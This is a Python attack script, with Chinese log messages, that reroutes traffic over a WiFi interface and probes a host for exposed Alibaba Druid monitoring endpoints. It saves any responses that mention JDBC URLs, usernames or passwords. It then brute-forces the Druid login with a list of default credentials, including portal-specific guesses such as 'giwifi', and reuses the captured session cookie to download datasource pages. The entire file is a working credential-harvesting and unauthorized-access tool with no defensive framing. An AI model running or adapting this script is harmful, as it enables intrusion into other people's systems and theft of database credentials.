import socket, subprocess, re, sys, time, os
BASE="/root/workspace/v5/portal-toolkit-v5"
LOG=open(os.path.join(BASE,"druid.txt"),"a",encoding="utf-8")
def p(*a):
    s=" ".join(str(x) for x in a); print(s,flush=True); LOG.write(s+"\n"); LOG.flush()
P="10.101.0.3"; PORT=8888
def ipof():
    o=subprocess.run(["ip","addr","show","wlan0"],capture_output=True,text=True).stdout
    m=re.search(r"inet (\d+\.\d+\.\d+\.\d+)",o); return m.group(1) if m else None
def route():
    for c in (["ip","route","replace","172.25.0.0/16","dev","wlan0","scope","link","table","500"],
              ["ip","route","replace","10.101.0.0/24","via","172.25.0.1","dev","wlan0","table","500"],
              ["ip","rule","del","pref","7900"],["ip","rule","del","pref","7901"],
              ["ip","rule","add","to","10.101.0.3/32","lookup","500","pref","7900"],
              ["ip","rule","add","to","172.25.0.0/16","lookup","500","pref","7901"]):
        subprocess.run(c,capture_output=True)
def ready():
    if not ipof(): return False
    s=socket.socket(); s.settimeout(4)
    try: s.connect((P,80)); return True
    except Exception: return False
    finally: s.close()
def req(path,method="GET",data=None,hdr=None,t=8):
    s=socket.socket(); s.settimeout(t)
    try:
        s.connect((P,PORT))
        h={"Host":P+":"+str(PORT),"User-Agent":"Mozilla/5.0","Accept":"*/*","Connection":"close"}
        if hdr: h.update(hdr)
        b=""
        if method=="POST":
            b=data or ""; h["Content-Type"]="application/x-www-form-urlencoded"
            h["Content-Length"]=str(len(b))
        r=method+" "+path+" HTTP/1.0\r\n"+"".join(k+": "+v+"\r\n" for k,v in h.items())+"\r\n"+b
        s.sendall(r.encode())
        d=b""
        while len(d)<500000:
            c=s.recv(16384)
            if not c: break
            d+=c
        raw=d.decode("latin1","replace")
        head,_,bd=raw.partition("\r\n\r\n")
        code=0
        m=re.search(r"HTTP/[\d.]+\s+(\d+)",head)
        if m: code=int(m.group(1))
        return code,head,bd
    except Exception as e: return 0,"","ERR "+str(e)
    finally:
        try: s.close()
        except Exception: pass
def save(n,b):
    fn=os.path.join(BASE,"artifacts",n)
    os.makedirs(os.path.dirname(fn),exist_ok=True)
    open(fn,"w",encoding="utf-8").write(b); return fn
p("="*60); p("Druid 探测 "+time.strftime("%H:%M:%S")); p("="*60)
for _ in range(7200):
    if ready(): break
    time.sleep(2)
else: p("等WiFi超时"); sys.exit(2)
route(); p("就绪 IP="+str(ipof()))
JSONS=["/druid/datasource.json","/druid/sql.json","/druid/websession.json",
 "/druid/api.json","/druid/wall.json","/druid/sqlwall.json",
 "/druid/basic.json","/druid/spring.json","/druid/index.json"]
p("\n--- ① .json 端点 ---")
got=None
for path in JSONS:
    if not ready(): p("网断"); sys.exit(3)
    c,h,b=req(path)
    if c==0: p("  ERR "+path); continue
    low=b.lower()
    hit=[k for k in ("jdbc","url","username","password","datasource","mysql") if k in low]
    if c==200 and len(b)>50:
        p("  ★★★ %d %6dB %s  %s"%(c,len(b),path,",".join(hit) or "-"))
        fn=save("druid_"+path.replace("/","_")[:40],b); p("       ->"+fn)
        p("       %r"%b[:400])
        if hit: got=b
    else: p("  %d %6dB %s"%(c,len(b),path))
    time.sleep(1.2)
if got: p("\n全文:\n"+got[:3000])
p("\n--- ② 默认口令 ---")
CR=[("admin","admin"),("druid","druid"),("admin","druid"),("druid","admin"),
 ("admin","123456"),("admin","password"),("root","root"),("admin","giwifi"),("admin","sdjsxy")]
ck=None
for u,pw in CR:
    if not ready(): p("网断"); sys.exit(3)
    c,h,b=req("/druid/submitLogin","POST","loginUsername="+u+"&loginPassword="+pw)
    low=b.lower()
    good=(c==200 and "error" not in low and ("success" in low or len(b)<40))
    p("  %-8s/%-10s -> %d %dB %r%s"%(u,pw,c,len(b),b[:50]," ★" if good else ""))
    if good:
        m=re.search(r"Set-Cookie:\s*([^;\r]+)",h,re.I)
        if m: ck=m.group(1); p("       cookie: "+ck)
        break
    time.sleep(1.2)
if ck:
    p("\n--- ③ 带 session 重读 ---")
    for path in ["/druid/datasource.html","/druid/index.html","/druid/datasource.json"]:
        c,h,b=req(path,hdr={"Cookie":ck})
        p("  %d %6dB %s"%(c,len(b),path))
        if c==200 and len(b)>300:
            fn=save("sess_"+path.replace("/","_")[:35],b); p("       ->"+fn); p("       %r"%b[:300])
else: p("\n 默认口令全失败")
p("\nDONE "+time.strftime("%H:%M:%S"))
